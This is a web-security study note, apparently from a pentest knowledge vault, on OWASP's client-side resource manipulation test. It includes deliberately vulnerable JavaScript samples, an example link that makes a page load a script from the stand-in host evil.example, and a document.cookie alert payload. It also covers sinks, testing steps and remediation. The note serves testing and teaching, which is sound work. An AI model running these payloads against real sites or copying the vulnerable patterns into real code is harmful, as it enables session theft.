# Client-Side Resource Manipulation

Client-side resource manipulation is an input-validation flaw where attacker-controlled data decides *where* a page's own JavaScript loads a resource from — a script, an iframe, a stylesheet, an AJAX endpoint — rather than *what* gets rendered into the page. OWASP tracks this as **WSTG-CLNT-06, Testing for Client-side Resource Manipulation**; it sits next to [[CSS-Injection]] as the second of the two "attacker steers a client-side data flow without touching the server" cases in this module.

> [!warning] Authorized use only
> Every payload below causes a victim's browser to fetch and, in some cases, execute attacker-hosted content. Use it only against systems you own or are explicitly authorized to test — a local lab, a deliberately vulnerable target, or a scoped engagement.

---

## Overview

The pattern: an `iframe`, `script`, `link`, `img`, `object`, or XHR call reads its source URL from something the attacker influences — a URL fragment, a query parameter, `postMessage` data, or a stored field — with no validation of that URL before it reaches the sink. WSTG calls the outcome "usually adopted to conduct XSS attacks," because the easiest exploitation path is pointing the sink at attacker-hosted JavaScript or HTML.

**This is not [[DOM-Based-Cross-Site-Scripting]] (WSTG-CLNT-01).** DOM XSS's sink renders or executes attacker-supplied *markup or code* directly (`innerHTML`, `eval`, `document.write`). Resource manipulation's sink is a *URL* that decides where an existing load points; the attacker doesn't inject content, they redirect a fetch the application was always going to make. The two chain constantly — a redirected script load is exactly how resource manipulation escalates into full script execution — but the vulnerable data flow and the fix (URL validation vs. output encoding) differ. It is also distinct from [[Client-Side-Path-Traversal]], which stays same-origin and re-routes only the *path* of a request; resource manipulation covers absolute, cross-origin URLs across every resource-loading tag, not just `fetch`/XHR paths. And it is distinct from an [[Open-Redirect-Exploitation|open redirect]] (WSTG-CLNT-04): a redirect sends the *user* somewhere visibly, in the address bar; resource manipulation redirects a *background* resource load the user never sees.

## How it works

WSTG's canonical example reads a script URL straight from the fragment and appends it to the DOM:

```html
<script>
var d = document.createElement("script");
if (location.hash.slice(1)) {
  d.src = location.hash.slice(1);
}
document.body.appendChild(d);
</script>
```

A link of `victim.example/#http://evil.example/js.js` loads and executes an attacker-hosted script with the victim's session context — full script execution, no HTML injection needed.

The second WSTG shape is more damaging because it touches CORS: the fragment supplies the URL for a cross-origin XHR, and the response is written into the page without escaping:

```javascript
var xhr = createCORSRequest('GET', location.hash.slice(1));
xhr.onreadystatechange = function () {
  if (this.readyState == 4 && this.status == 200) {
    document.getElementById('p').innerHTML = this.responseText;   // untainted-looking, attacker-controlled
  }
}
xhr.send(null);
```

Here the attacker's page grants the CORS request (it controls the responding origin), then returns HTML containing `<script>alert(document.cookie)</script>`, which lands in `innerHTML` and executes. Chaining resource manipulation into a permissive [[Cross-Origin-Resource-Sharing-(CORS)]] response is the difference between "loads a remote script" and "loads remote content the page then trusts."

## Injection points (sinks)

WSTG's published sink table, worth checking systematically against any page that builds one of these from untrusted input:

| Resource type | Tag | Sink attribute |
| --- | --- | --- |
| Frame | `iframe` | `src` |
| Link | `a` | `href` |
| AJAX request | `XMLHttpRequest.open()` | URL argument |
| Stylesheet | `link` | `href` |
| Image | `img` | `src` |
| Object | `object` | `data` |
| Script | `script` | `src` |

Prioritize the sinks that can carry executable content — `script src` and CORS-response-into-`innerHTML` above all — over ones limited to passive resource loads like `img src`.

## `data:` and `blob:` sources

Some of these sinks also accept `data:` and `blob:` schemes, and each carries different security behaviour worth knowing before rating a finding. Per the MDN origin model, a `data:` document gets a **unique opaque origin** in modern browsers — script inside it executes, but cannot read the embedding page's cookies, storage, or DOM, so `<iframe src="data:text/html,<script>...</script>">` runs code without inheriting the victim origin's session. A `blob:` URL differs: created in-page via `URL.createObjectURL()`, it **inherits the creating page's own origin** — a Blob built from attacker-influenced content with `type: "text/html"` and then navigated to executes with the victim origin's full session, which is why MIME-type allowlisting before any `createObjectURL()` call matters. Confirm which scheme a sink accepts before assuming "safe, opaque origin" or "same-origin, full impact" — they are not interchangeable.

## How to test

Enumerate every value that can reach one of the sinks above: fragment, query string, `postMessage`, stored fields, and API response fields the front end re-uses as a URL. For each, trace whether the value is validated against an origin/scheme allowlist before assignment. Confirm exploitation by pointing a script or iframe sink at a benign, attacker-controlled canary page and observing the load; escalate to `document.cookie`/session-context proof only within scope.

## Evidence to capture

The triggering URL (fragment or parameter), the resulting DOM/network state (DevTools Network tab showing the redirected load), and — for the CORS variant — the response headers proving the attacker origin was granted access.

## Detection and remediation

Never assign attacker-influenced data directly to a resource-loading sink. Validate against an allowlist of expected hosts/paths before assignment, and prefer relative URLs constructed by the application over absolute ones taken from input. Where cross-origin loads are legitimate, restrict [[Cross-Origin-Resource-Sharing-(CORS)]] to a specific, reviewed origin list rather than reflecting `Origin`. Escape any response content before it reaches `innerHTML`, or use `textContent`/a sanitizer. For defenders: alert on `script`/`iframe` elements created at runtime with `src` values pointing outside your asset domains, and on CORS responses granted to unexpected origins.

## References

- OWASP WSTG v4.2 — [Testing for Client-side Resource Manipulation](https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/11-Client-side_Testing/06-Testing_for_Client-side_Resource_Manipulation)
- MDN Web Docs — [Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy) (opaque origins, including `data:` documents)
- MDN Web Docs — [`URL.createObjectURL()`](https://developer.mozilla.org/en-US/docs/Web/API/URL/createObjectURL_static) and [`blob:` URI scheme](https://developer.mozilla.org/en-US/docs/Web/URI/Reference/Schemes/blob) (origin inheritance)

## Related

- [[DOM-Based-Cross-Site-Scripting]] — the sibling case where the sink renders content directly rather than choosing a resource's source.
- [[Client-Side-Path-Traversal]] — the same-origin, path-only variant of a controlled resource sink.
- [[Open-Redirect-Exploitation]] — the visible-navigation cousin of this invisible-background-load class.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — the policy that decides whether a manipulated cross-origin fetch actually succeeds.
- [[CSS-Injection]] — the neighbouring WSTG case for injected style rules rather than redirected resource sources.
- [[HTML-Injection-Vulnerability]] — what a manipulated resource sink most often escalates into once its response reaches the DOM.
